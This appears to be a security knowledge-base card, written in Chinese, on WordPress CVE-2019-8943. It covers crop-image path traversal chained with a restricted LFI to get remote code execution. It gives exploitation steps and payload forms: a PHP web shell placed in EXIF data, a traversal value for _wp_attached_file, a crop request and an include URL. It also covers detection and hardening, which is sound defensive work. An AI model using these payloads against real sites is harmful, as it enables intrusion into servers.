---
id: web-php-wordpress-wp-crop-image-meta-path-traversal-lfi-rce
title: WordPress 图像裁剪路径穿越（CVE-2019-8943）：受控 _wp_attached_file 进入 wp_crop_image，save 不滤 ../ 把含 PHP 代码的图片写入任意目录，配合受限 LFI 达成 RCE
type: scenario
domain: web
path: web/php/file-inclusion
technique: wordpress-wp-crop-image-meta-path-traversal-exif-lfi-rce
tags:
- wordpress
- php
- path-traversal
- file-inclusion
- image-crop
- exif
- authenticated
- rce
- cve-2019-8943
cve:
- CVE-2019-8943
severity: high
confidence: medium
affected_versions: WordPress 4.9.9 之前、5.0.1 之前（原文标记：该版本之前的 Meta 条目可修改为任意值；裁剪路径穿越报告基于 5.0.0）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1244
  verified_at: '2026-12-14T11:12:34+08:00'
  notes: 已对照原文与截图核对：wp_crop_image 取 get_post_meta(_wp_attached_file) 为源（img06）、本地缺失时按 uploads URL 下载、cropped- 前缀拼接+wp_mkdir_p+editor->save 不滤 ../（img07）、evil.jpg?shell.php 与 mime 扩展名追加、EXIF PHP+LFI 组合均与原文一致；CVE-2019-8943 与原文标记一致，affected_versions 保留。
url: /docs/web/php/file-inclusion/web-php-wordpress-wp-crop-image-meta-path-traversal-lfi-rce/
draft: false
kb_aliases:
- CVE-2019-8943
- WordPress 裁剪路径穿越
- wp_crop_image 路径穿越
- cropped- 前缀拼接
- evil.jpg?shell.php
- EXIF 注入 PHP 代码
- 图像编辑 LFI 组合
---

# 一句话结论

WordPress 的 `wp_crop_image()` 用 `get_post_meta($attachment_id, '_wp_attached_file')` 的返回值作为源文件名，而 `edit_post()` 的 meta 注入缺陷允许作者权限用户改写该 meta；当本地 `uploads/` 下找不到该文件时，WordPress 会把「uploads URL + 文件名」拼成 URL 远程下载（`?` 之后的内容被 HTTP 忽略，仍返回合法图片），裁剪结果再按 `str_replace(basename($src_file), 'cropped-'.basename($src_file), $src_file)` 拼路径、`wp_mkdir_p` 建目录、`$editor->save($dst_file)` 写盘，全程不滤 `../`。因此可把在 EXIF 中预置了 PHP 代码的图片写到任意目录（如受限 LFI 可包含的目录），再借本地文件包含执行，形成低权作者到 RCE 的完整链。

# 原理

- **数据流**：上传图片时 Meta 组件把文件名写入 `wp_postmeta._wp_attached_file`；用户裁剪图片时，`wp_crop_image($attachment_id, ...)` 用 `$src_file = $file = get_post_meta($attachment_id, '_wp_attached_file');` 取源文件名，之后交给 `wp_get_image_editor()` 加载、裁剪、保存。由于 `edit_post()` 可任意改写 meta（见 [[web-php-wordpress-edit-post-meta-attached-file-arbitrary-delete]]），`$src_file` 完全可控。
- **加载阶段的两种方式**：① 直接在 `wp-content/uploads` 下查找 `$src_file`；② 本地不存在时，用 `uploads` 目录 URL 与 `$src_file` 拼接下载 URL（插件可即时生成图片，故保留远程下载逻辑）。文件名拼接没有任何清理。
- **下载逻辑的绕过技巧**：把 `_wp_attached_file` 设为 `evil.jpg?shell.php`，拼出的 URL 为 `https://target/wp-content/uploads/evil.jpg?shell.php`，HTTP 服务忽略 `?` 之后内容，返回合法的 `evil.jpg`，从而满足「本地不存在但可下载到有效图片」的条件。
- **保存阶段的路径穿越**：`$dst_file = str_replace(basename($src_file), 'cropped-'.basename($src_file), $src_file);` 只给基本文件名加 `cropped-` 前缀；随后 `wp_mkdir_p(dirname($dst_file))` 创建目录、`$editor->save($dst_file)` 写入文件系统，`save()` 同样不做路径穿越过滤。由于 mime 类型会被追加为扩展名（如 `.jpg`），直接写 `.php` 不可行，但可用 `evil.jpg?/../../evil.jpg` 这类 payload 让拼接结果里的 `../` 把最终文件写到 uploads 之外的任意目录。
- **内容控制与执行**：图片本身必须是合法图片才能通过编辑器，但可在其 EXIF 元数据中写入 PHP 代码（`<?php ... ?>` 是文件内容的一部分）。文件写入受限 LFI 可包含的目录后，包含时按 PHP 解析文件内容即执行——这正是把「只能包含固定目录」的受限 LFI 升级为任意代码执行的关键。
- **成立前提**：低权账号可上传媒体并调用裁剪（`wp_ajax_crop_image`，带 nonce）；存在可写且可被 LFI 包含的目录；应用版本在受影响范围内。

# 触发条件

- WordPress 版本在原文标记范围内（4.9.9 之前、5.0.1 之前；裁剪路径穿越的 RIPS 报告基于 5.0.0）。
- 攻击者拥有作者及以上权限，能上传媒体、编辑自己的附件 meta，并取得裁剪请求所需 nonce。
- 服务器允许对自身 URL 发起 HTTP 下载（本地不存在 `$src_file` 时触发）；或目标文件在本地存在。
- 存在一个可写入、且能被某个本地文件包含点（如主题组件受限 LFI）包含的目录；图片 EXIF 中的 PHP 代码可被解析。

# 利用步骤

1. 准备一张合法图片，在 EXIF 字段中写入 PHP 代码（如 `<?php system($_GET[1]); ?>`）。
2. 以作者身份上传图片获得附件 ID；用 `edit_post` 的 `meta_input` 把 `_wp_attached_file` 改为带穿越的 payload，例如 `evil.jpg?/../../<目标目录>/evil.jpg`（先用 `evil.jpg?shell.php` 形态验证远程下载分支）。
3. 调用裁剪接口（`wp_ajax_crop_image`：`attachment_id`、`crop` 坐标/尺寸、nonce），触发 `wp_crop_image()`：加载/下载图片 → 裁剪 → `wp_mkdir_p` 建目录 → `save()` 写入。
4. 确认文件以 `cropped-` 前缀写到目标目录（如主题/可包含目录）。
5. 用受限 LFI 包含该图片文件，EXIF 中的 PHP 代码被执行，达成 RCE。

# PoC

无完整利用代码；关键数据形态如下：

```text
上传的图片：合法 JPEG/PNG，EXIF 字段含 <?php system($_GET[1]); ?>
meta_input[_wp_attached_file] = evil.jpg?/../../<可包含目录>/evil.jpg
裁剪请求：wp_ajax_crop_image（attachment_id=<id>、crop=...、nonce=<nonce>）
最终落盘：.../uploads/evil.jpg?/../../<可包含目录>/cropped-evil.jpg.jpg
包含：?file=<可包含目录>/cropped-evil.jpg.jpg&1=id
```

`?` 在本地路径中是普通文件名字符，`/../../` 在 unlink/save 时由文件系统解析为目录穿越；mime 扩展名会被追加，故最终文件名带 `.jpg`，需通过 LFI 包含执行而非直接访问。

# 变体与关联

- 前置 meta 注入卡：[[web-php-wordpress-edit-post-meta-attached-file-arbitrary-delete]]（同一 `edit_post` 任意 meta 写入缺陷，下游换成 unlink 删文件）。
- 组合的另一半：主题组件的受限 LFI（只能包含固定目录）——本卡负责把带 PHP 代码的图片写进该目录，二者组合成 RCE（该研究曾获 Pwnie Award 最佳服务器端漏洞）。
- 变体：若服务器无法远程下载，可先在 uploads 放置同名合法图片再裁剪；穿越 payload 也可换成其他 `../` 组合或绝对路径，取决于 `wp_mkdir_p`/`save` 的实现与权限。
- 关联：同目录下其他「上传/写入路径穿越 + 包含」链卡；WordPress 插件中的缩略图 LFI 链可对照。
- 边界：需要作者权限与裁剪 nonce；目标目录不可写或 LFI 点被移除/加固时链断开；修复版本已对 meta 与保存路径做校验。

# 检测与防御

- 防御：升级到修复版本（原文标记 4.9.9 / 5.0.1 及以后）；对 `_wp_attached_file` 等关键 meta 做路径校验（拒绝 `..`、`?`、绝对路径）；限制低权用户的图像编辑/裁剪能力。
- 检测：审计 `meta_input` 中出现 `..`、`?`、`cropped-` 组合的请求；监控 `wp-content/uploads` 之外新增的图片文件与 `wp_mkdir_p` 创建的异常目录；检查上传图片的 EXIF 中是否含 PHP 代码。
- 加固：`open_basedir` 限制 PHP 可访问目录；禁止低权目录中的文件被 include；对图片做 EXIF 清洗（剥离元数据）后再入库；文件完整性监控覆盖主题/插件目录。
